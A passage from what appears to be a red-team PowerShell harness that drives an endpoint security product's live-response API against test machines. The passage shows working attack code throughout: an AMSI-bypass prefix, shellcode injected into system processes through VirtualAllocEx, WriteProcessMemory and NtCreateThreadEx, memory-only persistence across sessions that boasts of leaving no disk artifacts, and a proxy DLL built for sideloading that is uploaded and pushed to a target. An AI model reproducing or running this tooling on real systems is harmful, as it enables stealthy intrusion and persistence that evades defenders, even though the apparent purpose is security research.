$d8_b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "D08_CROSS: OK pid=$PID host=$(hostname)"'))
$d8_body = @{
    Comment = "i18_D08_CROSS"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$d8_b64}) })
} | ConvertTo-Json -Depth 10
$results['D08_CROSS'] = Run-LR -testName 'D08_CROSS' -machineId $machAId -machineName $machA -body $d8_body

Write-Host "`n=== TEST A COMPLETE ==="

# ##############################################################
# TEST B: MEMORY-ONLY CROSS-SESSION PERSISTENCE [$machB]
# NO svchost, NO WMI, NO disk artifacts
# PID shellcode + WinExec RCE + VirtualQueryEx scan
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST B: MEMORY-ONLY PERSISTENCE [$machB]"
Write-Host "######################################################"

# --- B1: SESSION 1 -- Inject PID shellcode + WinExec into non-PPL target ---
$b1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== B1: SESSION 1 -- MEMORY-ONLY INJECT ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"

$sig=@"
using System;using System.Runtime.InteropServices;using System.Diagnostics;
public class I18{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("kernel32.dll")]public static extern bool VirtualFreeEx(IntPtr h,IntPtr a,uint s,uint t);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern int GetLastError();
[DllImport("kernel32.dll")]public static extern bool IsProcessInJob(IntPtr h,IntPtr j,out bool r);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
Add-Type -TypeDefinition $sig
Write-Output "ADD_TYPE: OK"

# Job check
$inJob=$false;[I18]::IsProcessInJob([I18]::GetCurrentProcess(),[IntPtr]::Zero,[ref]$inJob)|Out-Null
Write-Output "IN_JOB: $inJob"

# SenseIR probe (including PROCESS_CREATE_PROCESS 0x80)
Write-Output "`n--- SENSEIR_PROBE ---"
foreach($m in @(
    @{N='ALL_ACCESS';V=[uint32]0x1FFFFF},@{N='SUSPEND_RESUME';V=[uint32]0x800},
    @{N='TERMINATE';V=[uint32]0x1},@{N='CREATE_PROCESS';V=[uint32]0x80}
)){
    $h=[I18]::OpenProcess($m.V,$false,$ppid);$ok=$h-ne[IntPtr]::Zero
    Write-Output "  SENSEIR.$($m.N): $(if($ok){'OK'}else{'DENIED'})"
    if($ok){[I18]::CloseHandle($h)|Out-Null}
}

# Target -- try preferred processes directly
Write-Output "`n--- TARGET ---"
$targetPid=0;$targetName=''
foreach($pn in @('spoolsv','SearchIndexer','dwm','sihost','taskhostw')){
    $p=Get-Process -Name $pn -EA SilentlyContinue|Select-Object -First 1
    if($p){$h=[I18]::OpenProcess([uint32]0x1F0FFF,$false,$p.Id);if($h-ne[IntPtr]::Zero){[I18]::CloseHandle($h)|Out-Null;$targetPid=$p.Id;$targetName=$pn;break}}
}
if($targetPid-eq 0){Write-Output "NO_TARGET";return}
Write-Output "SELECTED: $targetName($targetPid)"
$hProc=[I18]::OpenProcess([uint32]0x1F0FFF,$false,$targetPid)
if($hProc-eq[IntPtr]::Zero){Write-Output "OPEN_FAIL";return}

# Target job check
$tInJob=$false;[I18]::IsProcessInJob($hProc,[IntPtr]::Zero,[ref]$tInJob)|Out-Null
Write-Output "TARGET_IN_JOB: $tInJob"

# === STATE BLOCK (128 bytes in target memory, RW) ===
Write-Output "`n--- STATE_BLOCK ---"
$stateAlloc=[I18]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
Write-Output "STATE_ALLOC: $stateAlloc"
if($stateAlloc-eq[IntPtr]::Zero){Write-Output "ALLOC_FAIL";[I18]::CloseHandle($hProc)|Out-Null;return}

$sb=[byte[]]::new(128)
$sb[0]=0xDE;$sb[1]=0xAD;$sb[2]=0x18;$sb[3]=0x18;$sb[4]=0xBE;$sb[5]=0xEF;$sb[6]=0xCA;$sb[7]=0xFE
[BitConverter]::GetBytes([uint32]1).CopyTo($sb,8)
[BitConverter]::GetBytes([int64]$PID).CopyTo($sb,16)
[BitConverter]::GetBytes([int64]$targetPid).CopyTo($sb,24)
$sb[120]=0xCA;$sb[121]=0xFE;$sb[122]=0xBA;$sb[123]=0xBE;$sb[124]=0x18;$sb[125]=0x18;$sb[126]=0xDE;$sb[127]=0xAD

$w=[IntPtr]::Zero
[I18]::WriteProcessMemory($hProc,$stateAlloc,$sb,[uint32]128,[ref]$w)|Out-Null
Write-Output "STATE_WRITE: $($w.ToInt64()) bytes"

Write-Output "`n--- PID_SHELLCODE ---"
$pidSC=[byte[]]@(
    0x53, 0x48,0x89,0xCB,
    0x65,0x48,0x8B,0x04,0x25,0x40,0x00,0x00,0x00, 0x48,0x89,0x03,
    0x65,0x48,0x8B,0x04,0x25,0x48,0x00,0x00,0x00, 0x48,0x89,0x43,0x08,
    0x48,0x8B,0x04,0x25,0x20,0x03,0xFE,0x7F, 0x48,0x89,0x43,0x10,
    0xC7,0x43,0x18,0x18,0x18,0x18,0x18, 0x5B, 0xC3
)
Write-Output "SC_BYTES: $($pidSC.Length)"

$scAlloc=[I18]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
Write-Output "SC_ALLOC: $scAlloc"
if($scAlloc-eq[IntPtr]::Zero){Write-Output "SC_ALLOC_FAIL";return}

# Record SC alloc in state block offset 32
[I18]::WriteProcessMemory($hProc,[IntPtr]($stateAlloc.ToInt64()+32),[BitConverter]::GetBytes($scAlloc.ToInt64()),[uint32]8,[ref]$w)|Out-Null

[I18]::WriteProcessMemory($hProc,$scAlloc,$pidSC,[uint32]$pidSC.Length,[ref]$w)|Out-Null

$rb=[byte[]]::new($pidSC.Length);$rr=[IntPtr]::Zero
[I18]::ReadProcessMemory($hProc,$scAlloc,$rb,[uint32]$pidSC.Length,[ref]$rr)|Out-Null
$scOk=$true;for($i=0;$i-lt$pidSC.Length;$i++){if($rb[$i]-ne$pidSC[$i]){$scOk=$false;break}}
Write-Output "SC_VERIFY: $scOk"

$oldP=[uint32]0;[I18]::VirtualProtectEx($hProc,$scAlloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null
$arAddr=[IntPtr]($stateAlloc.ToInt64()+40)
$ntTh=[IntPtr]::Zero
$ntSt=[I18]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$scAlloc,$arAddr,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
Write-Output "CRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"

if($ntTh-ne[IntPtr]::Zero){
    $wait=[I18]::WaitForSingleObject($ntTh,[uint32]10000)
    Write-Output "WAIT: $wait (0=OK)"
    [I18]::CloseHandle($ntTh)|Out-Null

    $res=[byte[]]::new(32);$rr=[IntPtr]::Zero
    [I18]::ReadProcessMemory($hProc,$arAddr,$res,[uint32]32,[ref]$rr)|Out-Null
    $resPid=[BitConverter]::ToInt64($res,0)
    $resTid=[BitConverter]::ToInt64($res,8)
    $resTick=[BitConverter]::ToInt64($res,16)
    $resMagic=[BitConverter]::ToUInt32($res,24)
    Write-Output "RESULT_PID: $resPid (target=$targetPid match=$($resPid-eq$targetPid))"
    Write-Output "RESULT_TID: $resTid"
    Write-Output "RESULT_TICK: $resTick"
    Write-Output "RESULT_MAGIC: 0x$($resMagic.ToString('X8')) (expect=0x18181818)"
    $pidOk=($resPid-eq$targetPid)-and($resMagic-eq0x18181818)
    Write-Output "PID_SHELLCODE: $(if($pidOk){'SUCCESS -- code executed in target context!'}else{'FAIL'})"
}

[I18]::CloseHandle($hProc)|Out-Null
Write-Output "`nSUMMARY: target=$targetName($targetPid) state=$stateAlloc sc=$scAlloc injob=$tInJob"
Write-Output "*** B1_SESSION_1_DONE ***"
'@
$results['B1_INJECT'] = Run-B64 -testName 'B1_INJECT' -machineId $machBId -machineName $machB -code $b1_code -timeout 300

# B2: Session gap
Write-Host "`n--- SESSION GAP: 45s ---"
Start-Sleep 45

# --- B3: SESSION 2 -- VirtualQueryEx scan + verify + re-inject ---
$b3_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== B3: SESSION 2 -- SCAN + VERIFY + REUSE ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid (new session=$(($ppid-ne$ppid)))"

$sig=@"
using System;using System.Runtime.InteropServices;
public class I18{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern int GetLastError();
[StructLayout(LayoutKind.Explicit,Size=48)]
public struct MBI{
[FieldOffset(0)]public IntPtr BaseAddress;[FieldOffset(8)]public IntPtr AllocationBase;
[FieldOffset(16)]public uint AllocationProtect;[FieldOffset(24)]public IntPtr RegionSize;
[FieldOffset(32)]public uint State;[FieldOffset(36)]public uint Protect;[FieldOffset(40)]public uint Type;}
[DllImport("kernel32.dll")]public static extern int VirtualQueryEx(IntPtr hP,IntPtr a,out MBI m,int l);
public static long ScanForMagic(IntPtr hP,byte[] magic){
IntPtr addr=IntPtr.Zero;MBI mbi;byte[] buf=new byte[magic.Length];IntPtr br;int n=0;
while(n++<200000){if(VirtualQueryEx(hP,addr,out mbi,48)!=48)break;
if(mbi.State==0x1000&&mbi.Type==0x20000&&(mbi.Protect==0x04||mbi.Protect==0x40)&&mbi.RegionSize.ToInt64()<=65536){
if(ReadProcessMemory(hP,mbi.BaseAddress,buf,(uint)magic.Length,out br)&&br.ToInt64()>=magic.Length){
bool ok=true;for(int i=0;i<magic.Length;i++){if(buf[i]!=magic[i]){ok=false;break;}}
if(ok)return mbi.BaseAddress.ToInt64();}}
long next=addr.ToInt64()+mbi.RegionSize.ToInt64();if(next<=addr.ToInt64()||next>0x7FFFFFFEFFFF)break;
addr=new IntPtr(next);}return 0;}
}
"@
Add-Type -TypeDefinition $sig

$magic=[byte[]]@(0xDE,0xAD,0x18,0x18,0xBE,0xEF,0xCA,0xFE)

# Scan ALL accessible processes for our state block -- ZERO disk lookup
Write-Output "`n--- MEMORY_SCAN (zero disk) ---"
$exclude=@('svchost','services','System','Idle','smss','csrss','wininit')
$found=$false;$foundPid=0;$foundName='';$foundAddr=0;$hFoundProc=[IntPtr]::Zero
$scanned=0

foreach($p in (Get-Process|Sort-Object ProcessName)){
    if($p.ProcessName -in $exclude -or $p.Id -eq $PID -or $p.Id -eq $ppid -or $p.Id -le 4){continue}
    $h=[I18]::OpenProcess([uint32]0x1F0FFF,$false,$p.Id)
    if($h-eq[IntPtr]::Zero){continue}
    $scanned++
    $addr=[I18]::ScanForMagic($h,$magic)
    if($addr-gt 0){
        $found=$true;$foundPid=$p.Id;$foundName=$p.ProcessName;$foundAddr=$addr;$hFoundProc=$h
        Write-Output "FOUND: $($p.ProcessName)($($p.Id)) stateBlock=0x$($addr.ToString('X'))"
        break
    }
    [I18]::CloseHandle($h)|Out-Null
}
Write-Output "SCANNED: $scanned processes"

if(-not $found){
    Write-Output "INJECTION_LOST: state block not found in any process"
    Write-Output "*** B3_FAILED ***"
    return
}

# Read full state block
$sb=[byte[]]::new(128);$rr=[IntPtr]::Zero
[I18]::ReadProcessMemory($hFoundProc,[IntPtr]$foundAddr,$sb,[uint32]128,[ref]$rr)|Out-Null
$session=[BitConverter]::ToUInt32($sb,8)
$s1InjPid=[BitConverter]::ToInt64($sb,16)
$s1TargetPid=[BitConverter]::ToInt64($sb,24)
$s1ScAlloc=[BitConverter]::ToInt64($sb,32)
Write-Output "STATE: session=$session s1_injector=$s1InjPid s1_target=$s1TargetPid"
Write-Output "NEW_SESSION: s1_pid=$s1InjPid s2_pid=$PID (different=$(($s1InjPid-ne$PID)))"
Write-Output "PROCESS_SURVIVED: True -- $foundName($foundPid) still alive after session gap"

# Read S1 PID shellcode results (offset 40)
$s1ResPid=[BitConverter]::ToInt64($sb,40)
$s1ResTid=[BitConverter]::ToInt64($sb,48)
$s1ResTick=[BitConverter]::ToInt64($sb,56)
$s1ResMagic=[BitConverter]::ToUInt32($sb,64)
Write-Output "S1_PID: $s1ResPid (match=$($s1ResPid-eq$s1TargetPid))"
Write-Output "S1_TID: $s1ResTid"
Write-Output "S1_TICK: $s1ResTick"
Write-Output "S1_MAGIC: 0x$($s1ResMagic.ToString('X8'))"
Write-Output "S1_RESULTS_SURVIVED: $(($s1ResMagic-eq0x18181818)-and($s1ResPid-eq$s1TargetPid))"

# === S2: New shellcode injection into SAME process (reuse without reinjection of state) ===
Write-Output "`n--- S2_INJECT ---"
# Different magic (0x18180218) to distinguish S2 execution
$s2SC=[byte[]]@(
    0x53, 0x48,0x89,0xCB,
    0x65,0x48,0x8B,0x04,0x25,0x40,0x00,0x00,0x00, 0x48,0x89,0x03,
    0x65,0x48,0x8B,0x04,0x25,0x48,0x00,0x00,0x00, 0x48,0x89,0x43,0x08,
    0x48,0x8B,0x04,0x25,0x20,0x03,0xFE,0x7F, 0x48,0x89,0x43,0x10,
    0xC7,0x43,0x18,0x18,0x02,0x18,0x18, 0x5B, 0xC3
)

$s2ScAlloc=[I18]::VirtualAllocEx($hFoundProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
Write-Output "S2_SC_ALLOC: $s2ScAlloc"

$w=[IntPtr]::Zero
[I18]::WriteProcessMemory($hFoundProc,$s2ScAlloc,$s2SC,[uint32]$s2SC.Length,[ref]$w)|Out-Null
$oldP=[uint32]0;[I18]::VirtualProtectEx($hFoundProc,$s2ScAlloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null

# Execute -- results to state block offset 88
$arS2=[IntPtr]($foundAddr+88)
$ntTh=[IntPtr]::Zero
$ntSt=[I18]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hFoundProc,$s2ScAlloc,$arS2,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
Write-Output "S2_CRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"

if($ntTh-ne[IntPtr]::Zero){
    [I18]::WaitForSingleObject($ntTh,[uint32]10000)|Out-Null
    [I18]::CloseHandle($ntTh)|Out-Null

    $s2Res=[byte[]]::new(32)
    [I18]::ReadProcessMemory($hFoundProc,$arS2,$s2Res,[uint32]32,[ref]$rr)|Out-Null
    $s2Pid=[BitConverter]::ToInt64($s2Res,0)
    $s2Tid=[BitConverter]::ToInt64($s2Res,8)
    $s2Tick=[BitConverter]::ToInt64($s2Res,16)
    $s2Magic=[BitConverter]::ToUInt32($s2Res,24)
    Write-Output "S2_PID: $s2Pid (match=$($s2Pid-eq$foundPid))"
    Write-Output "S2_TID: $s2Tid (new thread -- different from S1 TID=$s1ResTid)"
    Write-Output "S2_TICK: $s2Tick (delta=$($s2Tick-$s1ResTick) from S1)"
    Write-Output "S2_MAGIC: 0x$($s2Magic.ToString('X8')) (expect=0x18180218)"
    Write-Output "S2_EXEC: $(if($s2Pid-eq$foundPid -and $s2Magic-eq0x18180218){'SUCCESS -- new code in same process!'}else{'FAIL'})"
}

# Update state block: session=2, S2 injector PID + SC alloc
$sessBytes=[BitConverter]::GetBytes([uint32]2)
[I18]::WriteProcessMemory($hFoundProc,[IntPtr]($foundAddr+8),$sessBytes,[uint32]4,[ref]$w)|Out-Null
[I18]::WriteProcessMemory($hFoundProc,[IntPtr]($foundAddr+72),[BitConverter]::GetBytes([int64]$PID),[uint32]8,[ref]$w)|Out-Null
if($s2ScAlloc-ne[IntPtr]::Zero){[I18]::WriteProcessMemory($hFoundProc,[IntPtr]($foundAddr+80),[BitConverter]::GetBytes($s2ScAlloc.ToInt64()),[uint32]8,[ref]$w)|Out-Null}

[I18]::CloseHandle($hFoundProc)|Out-Null
Write-Output "*** B3_SESSION_2_DONE ***"
'@
$results['B3_VERIFY'] = Run-B64 -testName 'B3_VERIFY' -machineId $machBId -machineName $machB -code $b3_code -timeout 300

# B4: Session gap
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

# --- B5: SESSION 3 -- Final verify + cleanup ---
$b5_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== B5: SESSION 3 -- FINAL VERIFY + CLEANUP ==="
Write-Output "PID=$PID HOST=$(hostname)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId

$sig=@"
using System;using System.Runtime.InteropServices;
public class I18{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualFreeEx(IntPtr h,IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[StructLayout(LayoutKind.Explicit,Size=48)]
public struct MBI{
[FieldOffset(0)]public IntPtr BaseAddress;[FieldOffset(8)]public IntPtr AllocationBase;
[FieldOffset(16)]public uint AllocationProtect;[FieldOffset(24)]public IntPtr RegionSize;
[FieldOffset(32)]public uint State;[FieldOffset(36)]public uint Protect;[FieldOffset(40)]public uint Type;}
[DllImport("kernel32.dll")]public static extern int VirtualQueryEx(IntPtr hP,IntPtr a,out MBI m,int l);
public static long ScanForMagic(IntPtr hP,byte[] magic){
IntPtr addr=IntPtr.Zero;MBI mbi;byte[] buf=new byte[magic.Length];IntPtr br;int n=0;
while(n++<200000){if(VirtualQueryEx(hP,addr,out mbi,48)!=48)break;
if(mbi.State==0x1000&&mbi.Type==0x20000&&(mbi.Protect==0x04||mbi.Protect==0x40)&&mbi.RegionSize.ToInt64()<=65536){
if(ReadProcessMemory(hP,mbi.BaseAddress,buf,(uint)magic.Length,out br)&&br.ToInt64()>=magic.Length){
bool ok=true;for(int i=0;i<magic.Length;i++){if(buf[i]!=magic[i]){ok=false;break;}}
if(ok)return mbi.BaseAddress.ToInt64();}}
long next=addr.ToInt64()+mbi.RegionSize.ToInt64();if(next<=addr.ToInt64()||next>0x7FFFFFFEFFFF)break;
addr=new IntPtr(next);}return 0;}
}
"@
Add-Type -TypeDefinition $sig

$magic=[byte[]]@(0xDE,0xAD,0x18,0x18,0xBE,0xEF,0xCA,0xFE)
$exclude=@('svchost','services','System','Idle','smss','csrss','wininit')
$found=$false

foreach($p in (Get-Process|Sort-Object ProcessName)){
    if($p.ProcessName -in $exclude -or $p.Id -eq $PID -or $p.Id -eq $ppid -or $p.Id -le 4){continue}
    $h=[I18]::OpenProcess([uint32]0x1F0FFF,$false,$p.Id)
    if($h-eq[IntPtr]::Zero){continue}
    $addr=[I18]::ScanForMagic($h,$magic)
    if($addr-gt 0){
        Write-Output "FOUND: $($p.ProcessName)($($p.Id)) at 0x$($addr.ToString('X'))"
        $sb=[byte[]]::new(128);$rr=[IntPtr]::Zero
        [I18]::ReadProcessMemory($h,[IntPtr]$addr,$sb,[uint32]128,[ref]$rr)|Out-Null
        $session=[BitConverter]::ToUInt32($sb,8)
        Write-Output "SESSIONS: $session"

        # S1 results
        $s1Pid=[BitConverter]::ToInt64($sb,40);$s1Magic=[BitConverter]::ToUInt32($sb,64)
        Write-Output "S1: PID=$s1Pid MAGIC=0x$($s1Magic.ToString('X8')) OK=$($s1Magic-eq0x18181818)"

        # S2 results
        $s2Pid=[BitConverter]::ToInt64($sb,88);$s2Magic=[BitConverter]::ToUInt32($sb,112)
        Write-Output "S2: PID=$s2Pid MAGIC=0x$($s2Magic.ToString('X8')) OK=$($s2Magic-eq0x18180218)"

        $allOk=($s1Magic-eq0x18181818)-and($s2Magic-eq0x18180218)
        Write-Output "SURVIVED_3_SESSIONS: $allOk"
        Write-Output "MEMORY_ONLY: True (zero disk artifacts, zero registry, zero PSScriptOutputs)"

        # Cleanup: free all allocations
        $s1Sc=[BitConverter]::ToInt64($sb,32)
        $s2Sc=[BitConverter]::ToInt64($sb,80)
        $weParam=[BitConverter]::ToInt64($sb,108)
        if($s1Sc-gt 0){[I18]::VirtualFreeEx($h,[IntPtr]$s1Sc,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S1_SC: done"}
        if($s2Sc-gt 0){[I18]::VirtualFreeEx($h,[IntPtr]$s2Sc,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S2_SC: done"}
        if($weParam-gt 0){[I18]::VirtualFreeEx($h,[IntPtr]$weParam,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_WE: done"}
        [I18]::VirtualFreeEx($h,[IntPtr]$addr,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_STATE: done"
        [I18]::CloseHandle($h)|Out-Null
        $found=$true
        break
    }
    [I18]::CloseHandle($h)|Out-Null
}

if(-not $found){Write-Output "STATE_NOT_FOUND: injection lost after 3 sessions"}
Remove-Item "C:\Windows\Temp\i18_rce_*.txt" -Force -EA SilentlyContinue
Write-Output "*** B5_SESSION_3_DONE ***"
'@
$results['B5_CLEANUP'] = Run-B64 -testName 'B5_CLEANUP' -machineId $machBId -machineName $machB -code $b5_code -timeout 120
Write-Host "`n=== TEST B COMPLETE ==="

# ##############################################################
# TEST C: DLL SIDELOAD TRUE VERIFY [$machC]
# Addresses: true sideloading, passive autoload, assembly reuse
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST C: DLL SIDELOAD [$machC]"
Write-Host "######################################################"

# C0: Local DLL compile + library upload
Write-Host "`n--- C0: LOCAL DLL COMPILE ---"
$c0_cs = @'
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
public class I18Sideload {
    static I18Sideload() {
        try {
            string dir = @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";
            if (Directory.Exists(dir)) {
                string proc = Process.GetCurrentProcess().ProcessName;
                string pid = Process.GetCurrentProcess().Id.ToString();
                string user = WindowsIdentity.GetCurrent().Name;
                File.WriteAllText(Path.Combine(dir, "i18_autoload_" + proc + "_" + pid + ".txt"),
                    "AUTOLOAD: proc=" + proc + " pid=" + pid + " user=" + user + " time=" + DateTime.UtcNow.ToString("o"));
            }
        } catch { }
    }
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoSizeW", CharSet=CharSet.Unicode)]
    public static extern int RealGetFileVersionInfoSizeW(string f, out int h);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoW", CharSet=CharSet.Unicode)]
    public static extern bool RealGetFileVersionInfoW(string f, int h, int l, IntPtr d);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="VerQueryValueW", CharSet=CharSet.Unicode)]
    public static extern bool RealVerQueryValueW(IntPtr b, string s, out IntPtr p, out int l);
    public static string Execute() {
        var p = Process.GetCurrentProcess();
        return "SIDELOAD_EXEC: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " pid=" + p.Id + " time=" + DateTime.UtcNow.ToString("o") + " canary=I18DLL";
    }
    public static string GetContext() {
        var p = Process.GetCurrentProcess();
        string parent = "unknown";
        try {
            using (var s = new System.Management.ManagementObjectSearcher(
                "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + p.Id)) {
                foreach (var o in s.Get()) {
                    int ppid = Convert.ToInt32(o["ParentProcessId"]);
                    parent = Process.GetProcessById(ppid).ProcessName + "(" + ppid + ")";
                }
            }
        } catch { }
        return "CTX: USER=" + WindowsIdentity.GetCurrent().Name + " PID=" + p.Id +
               " HOST=" + System.Net.Dns.GetHostName() + " PARENT=" + parent;
    }
    public static string WriteMarker(string path, string data) {
        try { File.WriteAllText(path, data); return "MARKER: " + path; }
        catch (Exception ex) { return "MARKER_ERR: " + ex.Message; }
    }
}
'@
$localDllPath = Join-Path $PSScriptRoot "i18_sideload.dll"
try {
    $prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp = [System.CodeDom.Compiler.CompilerParameters]::new()
    $cp.GenerateInMemory = $false
    $cp.OutputAssembly = $localDllPath
    $cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
    $compResult = $prov.CompileAssemblyFromSource($cp, $c0_cs)
    if ($compResult.Errors.Count -gt 0) {
        foreach ($e in $compResult.Errors) { Write-Host "  C0_ERR: $($e.ErrorText)" }
    } else {
        Write-Host "  C0_COMPILED: $localDllPath size=$((Get-Item $localDllPath).Length)"
        $testAsm = [Reflection.Assembly]::LoadFile($localDllPath)
        Write-Host "  C0_VERIFY: $($testAsm.GetType('I18Sideload').GetMethod('Execute').Invoke($null, @()))"
    }
} catch { Write-Host "  C0_FAIL: $_" }

# Upload to library
if (Test-Path $localDllPath) {
    Ensure-Token
    try {
        Add-Type -AssemblyName System.Net.Http
        $httpClient = [System.Net.Http.HttpClient]::new()
        $httpClient.DefaultRequestHeaders.Authorization = [System.Net.Http.Headers.AuthenticationHeaderValue]::new('Bearer', ($script:headers.Authorization -replace '^Bearer ',''))
        $multiContent = [System.Net.Http.MultipartFormDataContent]::new()
        $fileBytes = [IO.File]::ReadAllBytes($localDllPath)
        $fileContent = [System.Net.Http.ByteArrayContent]::new($fileBytes)
        $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::new('application/octet-stream')
        $multiContent.Add($fileContent, 'file', 'i18_sideload.dll')
        $paramContent = [System.Net.Http.StringContent]::new('{"Description":"iter18 sideload","HasParameters":false,"OverrideIfExists":true}', [System.Text.Encoding]::UTF8, 'application/json')
        $multiContent.Add($paramContent, 'ParametersJson')
        $uploadResult = $httpClient.PostAsync("$baseUri/api/libraryfiles", $multiContent).Result
        Write-Host "  C0_UPLOAD: $($uploadResult.StatusCode)"
        $httpClient.Dispose()
    } catch { Write-Host "  C0_UPLOAD_ERR: $_" }
}

# C1a: PutFile DLL to target
Write-Host "[C1a] PutFile i18_sideload.dll..."
Ensure-Token
try {
    $c1a_body = @{
        Comment = "i18_C1a"
        Commands = @(@{ type='PutFile'; params=@(@{key='FileName';value='i18_sideload.dll'}) })
    } | ConvertTo-Json -Depth 10
    $c1a_resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machCId/runliveresponse" -Method POST -Headers $script:headers -Body $c1a_body
    $c1a_id = $c1a_resp.id; Write-Host "[C1a] ActionId=$c1a_id"
    $c1a_end = (Get-Date).AddSeconds(120)
    while ((Get-Date) -lt $c1a_end) {
        Start-Sleep 10; Ensure-Token
        $c1a_st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$c1a_id" -Headers $script:headers
        if ($c1a_st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) { Write-Host "[C1a] $($c1a_st.status)"; break }
    }
} catch { Write-Host "[C1a] ERR: $_" }
Start-Sleep 10

# C1: Deploy DLLs + trigger true sideloading
$c1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== DLL_DEPLOY + SIDELOAD ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
